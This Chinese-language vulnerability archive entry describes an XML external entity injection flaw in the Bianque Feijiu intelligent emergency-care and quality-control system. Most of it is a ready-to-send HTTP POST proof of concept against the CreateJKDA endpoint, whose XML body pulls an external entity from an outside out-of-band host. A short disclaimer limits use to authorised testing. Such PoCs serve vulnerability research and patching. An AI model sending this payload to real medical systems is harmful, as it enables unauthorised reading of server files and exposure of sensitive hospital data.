---
title: 扁鹊飞救智能急救与质控系统 /AppService/BQMedical/WebServiceForFirstaidApp.asmx/CreateJKDA XML 外部实体注入漏洞
cve: ''
severity: 高危
type: XML外部实体注入,HW-2025
vendor: ''
product: 扁鹊飞救
published: '2025-07-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/LF5cJQiB__OtNjAnHav9XG5PIAYx24wToV1JUBKftkzSggun4DcaJqc73w8SUye_yS_hFG46vVYApyRx0G7Fm0JGNQ67VUL7MeKw3xK45ByVuscLcIIszUqZxvHkv-vEgVJJRRwroRn6eIeOZZ41JF5i-3NYPEVOvR0F1ljEDZ97iwHWIIxVyROQzKqmnoNjr_7nW5t_1i9wDg
references:
- https://www.ddpoc.com/DVB-2025-9343.html
- https://cn-sec.com/archives/4294684.html
- https://www.tutusec.com/2111.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# 扁鹊飞救智能急救与质控系统 /AppService/BQMedical/WebServiceForFirstaidApp.asmx/CreateJKDA XML 外部实体注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LF5cJQiB__OtNjAnHav9XG5PIAYx24wToV1JUBKftkzSggun4DcaJqc73w8SUye_yS_hFG46vVYApyRx0G7Fm0JGNQ67VUL7MeKw3xK45ByVuscLcIIszUqZxvHkv-vEgVJJRRwroRn6eIeOZZ41JF5i-3NYPEVOvR0F1ljEDZ97iwHWIIxVyROQzKqmnoNjr_7nW5t_1i9wDg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML外部实体注入,HW-2025
- **影响产品**：扁鹊飞救
- **收录日期**：2025-07-09
- **PoC 状态**：Public

## 描述

扁鹊飞救智能急救与质控系统存在XML实体注入漏洞，攻击者可以通过构造恶意的XML请求读取服务器上的敏感文件，可能导致信息泄露或其他安全问题。

## PoC

```http
POST /AppService/BQMedical/WebServiceForFirstaidApp.asmx/CreateJKDA HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:139.0) Gecko/20100101 Firefox/139.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate, br, zstd
Content-Type: application/x-www-form-urlencoded
Connection: keep-alive
Upgrade-Insecure-Requests: 1
Content-Length: 136

requestXml=<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://fntcyekkma.lfcx.eu.org"> %remote;]>
```

独立文件：[`pocs/2025/2025_扁鹊飞救智能急救与质控系统-appservice-bqmedical-webserviceforfirstaidapp-asmx-createjkda-xml-外部实体注入漏洞.http`](../../pocs/2025/2025_扁鹊飞救智能急救与质控系统-appservice-bqmedical-webserviceforfirstaidapp-asmx-createjkda-xml-外部实体注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.ddpoc.com/DVB-2025-9343.html
- https://cn-sec.com/archives/4294684.html
- https://www.tutusec.com/2111.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
